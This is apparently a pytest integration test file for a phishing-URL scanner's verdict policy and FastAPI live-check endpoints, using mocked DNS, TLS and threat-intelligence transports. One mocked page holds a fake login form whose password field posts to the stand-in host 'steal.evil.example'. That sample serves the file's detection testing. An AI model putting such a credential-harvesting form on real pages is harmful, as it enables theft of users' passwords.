"""End-to-end Block 8 Policy v2, FastAPI opt-in live-check, batch-cap, and secret-safety tests.

Covers all Section 18.7 integration scenarios using deterministic mocked transports—never
visiting live phishing websites and never requiring external credentials.
"""

from __future__ import annotations

import logging
import socket
from datetime import UTC, datetime, timedelta
from typing import Any

import pytest
from fastapi.testclient import TestClient

from backend.app.core.config import Settings
from backend.app.main import create_app
from backend.app.security.dns_safety import PinnedDestination
from backend.app.security.safe_http_client import SafeHTTPClient, SingleHopFetchResult
from backend.app.services.explanation_engine import (
    ACTIVE_POLICY_VERSION,
    HISTORICAL_POLICY_V1_VERSION,
    POLICY_V1_TO_V2_CHANGELOG,
    EvidenceDirection,
    EvidenceScope,
    EvidenceSourceType,
    EvidenceStatus,
    EvidenceStrength,
    ExplanationEngineService,
    FinalVerdictCode,
    NormalizedEvidenceItem,
    get_active_policy_spec,
    get_policy_v1_spec,
)
from backend.app.services.live_security import (
    DNSIntelligenceService,
    LiveSecurityOrchestrator,
    RDAPIntelligenceService,
    RedirectAnalysisService,
    SafeHTMLInspectionService,
    TLSIntelligenceService,
)
from backend.app.services.live_security.threat_intelligence import (
    PhishTankAdapter,
    ThreatIntelligenceService,
    URLhausAdapter,
)
from tests.unit.test_explanation_engine_policy import NOW_ISO, _make_domain, _make_ml


def _make_ti_item(
    *,
    reason_code: str = "THREAT_INTEL_PHISHING_MATCH",
    provider_id: str = "phishtank",
    provider_name: str = "PhishTank",
    threat_category: str = "phishing",
    scope: EvidenceScope = EvidenceScope.EXACT_URL,
    authoritative: bool = True,
    fresh: bool = True,
) -> NormalizedEvidenceItem:
    return NormalizedEvidenceItem(
        evidence_id=f"ev_live_ti_{provider_id}",
        source=EvidenceSourceType.THREAT_INTELLIGENCE,
        category="threat_intelligence",
        reason_code=reason_code,
        status=EvidenceStatus.POSITIVE,
        direction=EvidenceDirection.CONCERNING,
        strength=EvidenceStrength.STRONG if authoritative else EvidenceStrength.MODERATE,
        scope=scope,
        freshness="fresh" if fresh else "stale",
        description=f"{provider_name} reported a {threat_category} match.",
        details={
            "provider_id": provider_id,
            "provider_name": provider_name,
            "threat_category": threat_category,
            "authoritative": authoritative,
            "fresh": fresh,
        },
        timestamp_utc=NOW_ISO,
        source_version=f"{provider_id}_adapter_v1",
    )


# ===========================================================================
# 1. FULL POLICY V2 EVIDENCE-COMBINATION MATRIX (SECTION 18.7)
# ===========================================================================


@pytest.mark.integration
def test_policy_v2_comprehensive_live_evidence_combinations() -> None:
    """Verify every required Section 18.7 live-plus-offline decision and explanation invariant."""
    engine = ExplanationEngineService()
    assert engine.policy_version == ACTIVE_POLICY_VERSION == "risk_policy_v2"
    assert len(POLICY_V1_TO_V2_CHANGELOG) >= 4
    assert get_policy_v1_spec().policy_version == HISTORICAL_POLICY_V1_VERSION
    assert get_active_policy_spec().policy_version == "risk_policy_v2"

    # 1. ML phishing + official domain + valid TLS -> mixed_signals (HTTPS never proves safety!)
    tls_valid = NormalizedEvidenceItem(
        evidence_id="ev_live_tls_01",
        source=EvidenceSourceType.TLS,
        category="tls_certificate",
        reason_code="TLS_CERTIFICATE_VALID",
        status=EvidenceStatus.POSITIVE,
        direction=EvidenceDirection.REASSURING,
        strength=EvidenceStrength.LOW,
        scope=EvidenceScope.HOSTNAME,
        freshness="fresh",
        description="Valid TLS certificate matched paypal.com.",
        details={"hostname": "www.paypal.com"},
        timestamp_utc=NOW_ISO,
    )
    out_1 = engine.evaluate(
        scan_id="v2-1",
        submitted_url="https://www.paypal.com/login",
        normalized_url="https://www.paypal.com/login",
        checked_at_utc=NOW_ISO,
        model_evidence=_make_ml(predicted_class=1, predicted_label="phishing", raw_score=0.82),
        domain_evidence=_make_domain(
            hostname="www.paypal.com", official_brand=("paypal", "PayPal", "paypal.com", False)
        ),
        extra_evidence=[tls_valid],
    )
    assert out_1.final_assessment.verdict == FinalVerdictCode.MIXED_SIGNALS
    assert "does not prove" in out_1.explanation.text.lower()

    # 2. ML phishing + fresh verified PhishTank exact-URL match -> likely_malicious
    out_2 = engine.evaluate(
        scan_id="v2-2",
        submitted_url="https://paypal-secure-login.example/verify",
        normalized_url="https://paypal-secure-login.example/verify",
        checked_at_utc=NOW_ISO,
        model_evidence=_make_ml(predicted_class=1, predicted_label="phishing", raw_score=0.95),
        domain_evidence=_make_domain(
            hostname="paypal-secure-login.example",
            impersonation=("paypal", "PayPal", "BRAND_WITH_SECURITY_KEYWORDS", "paypal-secure-login"),
        ),
        extra_evidence=[_make_ti_item()],
    )
    assert out_2.final_assessment.verdict == FinalVerdictCode.LIKELY_MALICIOUS
    assert out_2.final_assessment.applied_rule_id == "RULE_V2_AUTHORITATIVE_EXACT_URL_THREAT_MATCH"
    assert "phishtank" in out_2.explanation.text.lower()

    # 3. ML legit + fresh verified PhishTank exact-URL match -> likely_malicious
    out_3 = engine.evaluate(
        scan_id="v2-3",
        submitted_url="https://stealth-phish.example/auth",
        normalized_url="https://stealth-phish.example/auth",
        checked_at_utc=NOW_ISO,
        model_evidence=_make_ml(predicted_class=0, predicted_label="legitimate", raw_score=0.12),
        domain_evidence=_make_domain(hostname="stealth-phish.example"),
        extra_evidence=[_make_ti_item()],
    )
    assert out_3.final_assessment.verdict == FinalVerdictCode.LIKELY_MALICIOUS
    assert "takes precedence" in out_3.explanation.text.lower()

    # 4. ML legit + fresh URLhaus exact-URL malware match -> likely_malicious (STRICTLY malware wording!)
    out_4 = engine.evaluate(
        scan_id="v2-4",
        submitted_url="https://dropper-host.example/payload.exe",
        normalized_url="https://dropper-host.example/payload.exe",
        checked_at_utc=NOW_ISO,
        model_evidence=_make_ml(predicted_class=0, predicted_label="legitimate", raw_score=0.11),
        domain_evidence=_make_domain(hostname="dropper-host.example"),
        extra_evidence=[
            _make_ti_item(
                reason_code="THREAT_INTEL_MALWARE_MATCH",
                provider_id="urlhaus",
                provider_name="URLhaus",
                threat_category="malware_distribution",
            )
        ],
    )
    assert out_4.final_assessment.verdict == FinalVerdictCode.LIKELY_MALICIOUS
    assert "malware distribution" in out_4.explanation.text.lower()
    assert "download" in out_4.recommended_action.text.lower()

    # 5. ML phishing + unavailable RDAP -> suspicious (honest unavailable note)
    rdap_unavail = NormalizedEvidenceItem(
        evidence_id="ev_live_rdap_01",
        source=EvidenceSourceType.RDAP,
        category="domain_registration",
        reason_code="RDAP_UNAVAILABLE",
        status=EvidenceStatus.UNAVAILABLE,
        direction=EvidenceDirection.UNKNOWN,
        scope=EvidenceScope.REGISTRABLE_DOMAIN,
        freshness="unknown",
        description="RDAP lookup timed out.",
        timestamp_utc=NOW_ISO,
    )
    out_5 = engine.evaluate(
        scan_id="v2-5",
        submitted_url="https://odd-login.example/verify",
        normalized_url="https://odd-login.example/verify",
        checked_at_utc=NOW_ISO,
        model_evidence=_make_ml(predicted_class=1, predicted_label="phishing", raw_score=0.80),
        domain_evidence=_make_domain(hostname="odd-login.example"),
        extra_evidence=[rdap_unavail],
    )
    assert out_5.final_assessment.verdict == FinalVerdictCode.SUSPICIOUS
    assert "registration records were unavailable" in out_5.explanation.text.lower()

    # 6. Verified official domain + exact-URL threat match (compromised/UGC page) -> likely_malicious + conflict=True
    out_6 = engine.evaluate(
        scan_id="v2-6",
        submitted_url="https://github.com/bad-actor/phish-page",
        normalized_url="https://github.com/bad-actor/phish-page",
        checked_at_utc=NOW_ISO,
        model_evidence=_make_ml(predicted_class=0, predicted_label="legitimate", raw_score=0.20),
        domain_evidence=_make_domain(
            hostname="github.com", official_brand=("github", "GitHub", "github.com", True)
        ),
        extra_evidence=[_make_ti_item(scope=EvidenceScope.EXACT_URL)],
    )
    assert out_6.final_assessment.verdict == FinalVerdictCode.LIKELY_MALICIOUS
    assert out_6.final_assessment.has_conflicting_signals is True
    assert "compromised or abusive" in out_6.explanation.text.lower()

    # 7. Verified official domain + broad registrable-domain threat match -> mixed_signals (never condemns all pages!)
    out_7 = engine.evaluate(
        scan_id="v2-7",
        submitted_url="https://github.com/legit-repo",
        normalized_url="https://github.com/legit-repo",
        checked_at_utc=NOW_ISO,
        model_evidence=_make_ml(predicted_class=0, predicted_label="legitimate", raw_score=0.05),
        domain_evidence=_make_domain(
            hostname="github.com", official_brand=("github", "GitHub", "github.com", True)
        ),
        extra_evidence=[_make_ti_item(scope=EvidenceScope.REGISTRABLE_DOMAIN)],
    )
    assert out_7.final_assessment.verdict == FinalVerdictCode.MIXED_SIGNALS
    assert out_7.final_assessment.applied_rule_id == "RULE_V2_DOMAIN_WIDE_THREAT_CONFLICTS_OFFICIAL"

    # 8. Cross-domain URL shortener redirect (ML legit) -> no_strong_indicators + explains final destination
    redir_cross = NormalizedEvidenceItem(
        evidence_id="ev_live_redirect_01",
        source=EvidenceSourceType.REDIRECT_ANALYSIS,
        category="redirect_context",
        reason_code="REDIRECT_CROSS_DOMAIN",
        status=EvidenceStatus.POSITIVE,
        direction=EvidenceDirection.NEUTRAL,
        scope=EvidenceScope.REDIRECT_DESTINATION,
        freshness="fresh",
        description="Redirected from short.example to destination.example.",
        details={"original_hostname": "short.example", "final_hostname": "destination.example", "redirect_count": 2},
        timestamp_utc=NOW_ISO,
    )
    out_8 = engine.evaluate(
        scan_id="v2-8",
        submitted_url="https://short.example/abc",
        normalized_url="https://short.example/abc",
        checked_at_utc=NOW_ISO,
        model_evidence=_make_ml(predicted_class=0, predicted_label="legitimate", raw_score=0.08),
        domain_evidence=_make_domain(hostname="short.example"),
        extra_evidence=[redir_cross],
    )
    assert out_8.final_assessment.verdict == FinalVerdictCode.NO_STRONG_INDICATORS
    assert "destination.example" in out_8.explanation.text.lower()

    # 9. TLS hostname mismatch -> suspicious on unverified domain, mixed_signals on official domain
    tls_mismatch = NormalizedEvidenceItem(
        evidence_id="ev_live_tls_01",
        source=EvidenceSourceType.TLS,
        category="tls_certificate",
        reason_code="TLS_HOSTNAME_MISMATCH",
        status=EvidenceStatus.POSITIVE,
        direction=EvidenceDirection.CONCERNING,
        strength=EvidenceStrength.MODERATE,
        scope=EvidenceScope.HOSTNAME,
        freshness="fresh",
        description="Certificate hostname mismatch.",
        details={"hostname": "mismatch.example"},
        timestamp_utc=NOW_ISO,
    )
    out_9a = engine.evaluate(
        scan_id="v2-9a",
        submitted_url="https://mismatch.example/",
        normalized_url="https://mismatch.example/",
        checked_at_utc=NOW_ISO,
        model_evidence=_make_ml(predicted_class=0, predicted_label="legitimate", raw_score=0.10),
        domain_evidence=_make_domain(hostname="mismatch.example"),
        extra_evidence=[tls_mismatch],
    )
    assert out_9a.final_assessment.verdict == FinalVerdictCode.SUSPICIOUS
    assert out_9a.final_assessment.applied_rule_id == "RULE_V2_LIVE_TECHNICAL_SECURITY_CONCERN"

    out_9b = engine.evaluate(
        scan_id="v2-9b",
        submitted_url="https://www.paypal.com/",
        normalized_url="https://www.paypal.com/",
        checked_at_utc=NOW_ISO,
        model_evidence=_make_ml(predicted_class=0, predicted_label="legitimate", raw_score=0.10),
        domain_evidence=_make_domain(
            hostname="www.paypal.com", official_brand=("paypal", "PayPal", "paypal.com", False)
        ),
        extra_evidence=[tls_mismatch],
    )
    assert out_9b.final_assessment.verdict == FinalVerdictCode.MIXED_SIGNALS
    assert out_9b.final_assessment.applied_rule_id == "RULE_V2_OFFICIAL_DOMAIN_WITH_LIVE_CONCERN"

    # 10. Shared-hosting tenant + fresh exact-URL TI match -> likely_malicious (page-level scope!)
    out_10 = engine.evaluate(
        scan_id="v2-10",
        submitted_url="https://evil-tenant.github.io/fake-login",
        normalized_url="https://evil-tenant.github.io/fake-login",
        checked_at_utc=NOW_ISO,
        model_evidence=_make_ml(predicted_class=0, predicted_label="legitimate", raw_score=0.15),
        domain_evidence=_make_domain(
            hostname="evil-tenant.github.io", shared_hosting_provider="GitHub Pages"
        ),
        extra_evidence=[_make_ti_item()],
    )
    assert out_10.final_assessment.verdict == FinalVerdictCode.LIKELY_MALICIOUS
    assert "specific user-hosted page" in out_10.explanation.text.lower()

    # 11. DNS NXDOMAIN alone AND RDAP recently registered alone NEVER escalate to suspicious!
    dns_nx = NormalizedEvidenceItem(
        evidence_id="ev_live_dns_01",
        source=EvidenceSourceType.DNS,
        category="dns_resolution",
        reason_code="DNS_NXDOMAIN",
        status=EvidenceStatus.NEGATIVE,
        direction=EvidenceDirection.NEUTRAL,
        scope=EvidenceScope.HOSTNAME,
        freshness="fresh",
        description="Domain does not exist in DNS.",
        timestamp_utc=NOW_ISO,
    )
    rdap_new = NormalizedEvidenceItem(
        evidence_id="ev_live_rdap_01",
        source=EvidenceSourceType.RDAP,
        category="domain_registration",
        reason_code="RDAP_RECENTLY_REGISTERED",
        status=EvidenceStatus.POSITIVE,
        direction=EvidenceDirection.CONCERNING,
        strength=EvidenceStrength.LOW,
        scope=EvidenceScope.REGISTRABLE_DOMAIN,
        freshness="fresh",
        description="Registered 7 days ago.",
        details={"domain_age_days": 7},
        timestamp_utc=NOW_ISO,
    )
    out_11a = engine.evaluate(
        scan_id="v2-11a",
        submitted_url="https://nxdomain-site.example/",
        normalized_url="https://nxdomain-site.example/",
        checked_at_utc=NOW_ISO,
        model_evidence=_make_ml(predicted_class=0, predicted_label="legitimate", raw_score=0.05),
        domain_evidence=_make_domain(hostname="nxdomain-site.example"),
        extra_evidence=[dns_nx],
    )
    assert out_11a.final_assessment.verdict == FinalVerdictCode.NO_STRONG_INDICATORS
    assert "no active domain records" in out_11a.explanation.text.lower()

    out_11b = engine.evaluate(
        scan_id="v2-11b",
        submitted_url="https://new-startup.example/",
        normalized_url="https://new-startup.example/",
        checked_at_utc=NOW_ISO,
        model_evidence=_make_ml(predicted_class=0, predicted_label="legitimate", raw_score=0.05),
        domain_evidence=_make_domain(hostname="new-startup.example"),
        extra_evidence=[rdap_new],
    )
    assert out_11b.final_assessment.verdict == FinalVerdictCode.NO_STRONG_INDICATORS
    assert "registered recently" in out_11b.explanation.text.lower()


# ===========================================================================
# 2. END-TO-END FASTAPI OPT-IN LIVE CHECKS, BATCH CAPS & SECRET SAFETY
# ===========================================================================


@pytest.mark.integration
def test_fastapi_default_offline_config_disabled_batch_cap_and_zero_secret_leakage(
    monkeypatch: pytest.MonkeyPatch,
    caplog: pytest.LogCaptureFixture,
) -> None:
    """Verify default offline zero-socket mode, live batch cap=5, config-disabled honesty, and zero secret leaks."""
    secret_pt = "SUPER_SECRET_PHISHTANK_TOKEN_XYZ"
    secret_uh = "SUPER_SECRET_URLHAUS_KEY_ABC"
    secret_wr = "SUPER_SECRET_WEBRISK_KEY_999"

    settings = Settings(
        rate_limit_enabled=False,
        enable_active_checks=False,
        enable_html_inspection=False,
        threat_intel_enabled=False,
        phishtank_api_key=secret_pt,
        urlhaus_auth_key=secret_uh,
        google_webrisk_api_key=secret_wr,
    )
    # Secrets MUST NOT appear even in repr(settings)!
    settings_repr = repr(settings)
    assert secret_pt not in settings_repr
    assert secret_uh not in settings_repr
    assert secret_wr not in settings_repr

    # Strictly forbid ANY outbound socket while active checks are disabled!
    def _forbid_net(*args: Any, **kwargs: Any) -> Any:
        raise AssertionError("No outbound network calls allowed when active checks are disabled!")

    monkeypatch.setattr(socket, "getaddrinfo", _forbid_net)
    monkeypatch.setattr(socket, "create_connection", _forbid_net)

    app = create_app(settings=settings)
    with caplog.at_level(logging.INFO), TestClient(app) as client:
        # 1. Default /scan with no live_checks -> strictly offline
        r_default = client.post("/api/v1/scan", json={"url": "https://www.example.com/"})
        assert r_default.status_code == 200
        b_def = r_default.json()
        assert b_def["metadata"]["offline_analysis"] is True
        assert b_def["live_security"] is None
        assert b_def["metadata"]["external_providers_contacted"] == []

        # 2. Requesting live checks when backend config has active checks disabled -> honest unavailable, ZERO network!
        r_opt = client.post(
            "/api/v1/scan",
            json={
                "url": "https://www.example.com/",
                "live_checks": {
                    "dns": True,
                    "rdap": True,
                    "tls": True,
                    "redirect_analysis": True,
                    "live_page_inspection": True,
                    "threat_intelligence": True,
                },
                "third_party_url_sharing_consent": False,
            },
        )
        assert r_opt.status_code == 200
        b_opt = r_opt.json()
        assert b_opt["metadata"]["offline_analysis"] is True
        assert b_opt["live_security"]["dns"]["status"] == "unavailable"
        assert b_opt["live_security"]["live_page_inspection"]["status"] == "disabled_by_config"
        assert b_opt["live_security"]["threat_intelligence"]["status"] == "consent_required"
        assert b_opt["metadata"]["external_providers_contacted"] == []

        # 3. Live-enabled batch enforces strict max 5 (6 fails 400; 5 succeeds; offline 6 succeeds!)
        six_urls = [f"https://site-{i}.example/" for i in range(6)]
        r_batch_live_6 = client.post(
            "/api/v1/scan/batch",
            json={"urls": six_urls, "live_checks": {"dns": True}},
        )
        assert r_batch_live_6.status_code == 400
        assert r_batch_live_6.json()["error"]["code"] == "RESOURCE_LIMIT_EXCEEDED"
        assert r_batch_live_6.json()["error"]["details"]["max_batch_size"] == 5

        r_batch_live_5 = client.post(
            "/api/v1/scan/batch",
            json={"urls": six_urls[:5], "live_checks": {"dns": True}},
        )
        assert r_batch_live_5.status_code == 200
        assert r_batch_live_5.json()["max_batch_size"] == 5

        r_batch_off_6 = client.post("/api/v1/scan/batch", json={"urls": six_urls})
        assert r_batch_off_6.status_code == 200
        assert r_batch_off_6.json()["max_batch_size"] == 20

        # 4. Verify ZERO API keys leaked across /health, /ready, /openapi.json, scan responses, or logs!
        for resp_text in (
            client.get("/api/v1/health").text,
            client.get("/api/v1/ready").text,
            client.get("/openapi.json").text,
            r_opt.text,
            caplog.text,
        ):
            assert secret_pt not in resp_text
            assert secret_uh not in resp_text
            assert secret_wr not in resp_text


@pytest.mark.integration
def test_fastapi_live_orchestrator_end_to_end_with_mocked_transports() -> None:
    """Wire mocked SSRF-safe live services into FastAPI and verify full live scan + Policy v2 verdict."""
    settings = Settings(
        rate_limit_enabled=False,
        enable_active_checks=True,
        enable_html_inspection=True,
        threat_intel_enabled=True,
        phishtank_enabled=True,
        phishtank_api_key="MOCK_PT",
        urlhaus_enabled=True,
        urlhaus_auth_key="MOCK_UH",
    )

    def _always_pub_dns(host: str, qt: float, tt: float) -> list[str]:
        _ = (host, qt, tt)
        return ["93.184.216.34"]

    def _mock_hop(
        pinned: PinnedDestination,
        method: str,
        headers: dict[str, str],
        body_in: bytes | None,
        *rest: Any,
    ) -> SingleHopFetchResult:
        _ = (method, headers, rest)
        url = pinned.target.canonical_url
        target = pinned.target
        body = (body_in or b"").decode("utf-8", errors="ignore")
        if "checkurl.phishtank.com" in url and "confirmed-phish.example" in body:
            payload = (
                '{"results":{"in_database":true,"valid":true,"verified":true,'
                f'"verified_at":"{datetime.now(UTC).isoformat()}"'
                "}}"
            ).encode()
            return SingleHopFetchResult(
                target=target, pinned=pinned, status_code=200, headers={"content-type": "application/json"}, body=payload
            )
        if "urlhaus-api.abuse.ch" in url:
            return SingleHopFetchResult(
                target=target,
                pinned=pinned,
                status_code=200,
                headers={"content-type": "application/json"},
                body=b'{"query_status":"no_results"}',
            )
        html = b"<html><title>Verify</title><form action='https://steal.evil.example/post'><input type='password'></form></html>"
        return SingleHopFetchResult(
            target=target,
            pinned=pinned,
            status_code=200,
            headers={"content-type": "text/html"},
            body=html,
            wire_bytes_read=len(html),
            decompressed_bytes=len(html),
        )

    mock_http = SafeHTTPClient(address_resolver=_always_pub_dns, hop_executor=_mock_hop)
    future_exp = (datetime.now(UTC) + timedelta(days=60)).strftime("%b %d %H:%M:%S %Y GMT")
    past_start = (datetime.now(UTC) - timedelta(days=10)).strftime("%b %d %H:%M:%S %Y GMT")

    mock_orch = LiveSecurityOrchestrator(
        settings=settings,
        dns_service=DNSIntelligenceService(
            record_query_fn=lambda h, rt, to: (["93.184.216.34"], 120) if rt == "A" else ([], None)
        ),
        rdap_service=RDAPIntelligenceService(http_client=mock_http),
        tls_service=TLSIntelligenceService(
            address_resolver=_always_pub_dns,
            handshake_fn=lambda p, to: (
                "TLSv1.3",
                {
                    "subject": ((("commonName", p.target.hostname),),),
                    "issuer": ((("organizationName", "Mock CA"),),),
                    "notBefore": past_start,
                    "notAfter": future_exp,
                },
            ),
        ),
        redirect_service=RedirectAnalysisService(http_client=mock_http),
        html_service=SafeHTMLInspectionService(http_client=mock_http),
        threat_intel_service=ThreatIntelligenceService(
            enabled=True,
            adapters=[
                PhishTankAdapter(enabled=True, api_key="MOCK_PT", http_client=mock_http),
                URLhausAdapter(enabled=True, auth_key="MOCK_UH", http_client=mock_http),
            ],
        ),
        http_client=mock_http,
    )

    app = create_app(settings=settings)
    with TestClient(app) as client:
        # Inject deterministic orchestrator on initialized runtime container
        client.app.state.container.scan_service._live_orchestrator = mock_orch

        r = client.post(
            "/api/v1/scan",
            json={
                "url": "https://confirmed-phish.example/login",
                "live_checks": {
                    "dns": True,
                    "tls": True,
                    "redirect_analysis": True,
                    "live_page_inspection": True,
                    "threat_intelligence": True,
                },
                "third_party_url_sharing_consent": True,
            },
        )
        assert r.status_code == 200
        body = r.json()
        assert body["metadata"]["offline_analysis"] is False
        assert body["final_assessment"]["verdict"] == "likely_malicious"
        assert body["final_assessment"]["applied_rule_id"] == "RULE_V2_AUTHORITATIVE_EXACT_URL_THREAT_MATCH"
        assert "phishtank" in body["metadata"]["external_providers_contacted"]
        assert body["live_security"]["dns"]["status"] == "resolved"
        assert body["live_security"]["tls"]["status"] == "valid"
        assert body["live_security"]["live_page_inspection"]["status"] == "inspected"
        assert body["live_security"]["live_page_inspection"]["raw_html_retained"] is False
        assert "live_dns" in body["checks_performed"]
        assert "live_threat_intelligence" in body["checks_performed"]
        assert "rdap" in body["checks_not_performed"]
        assert "phishtank" in body["explanation"]["text"].lower()
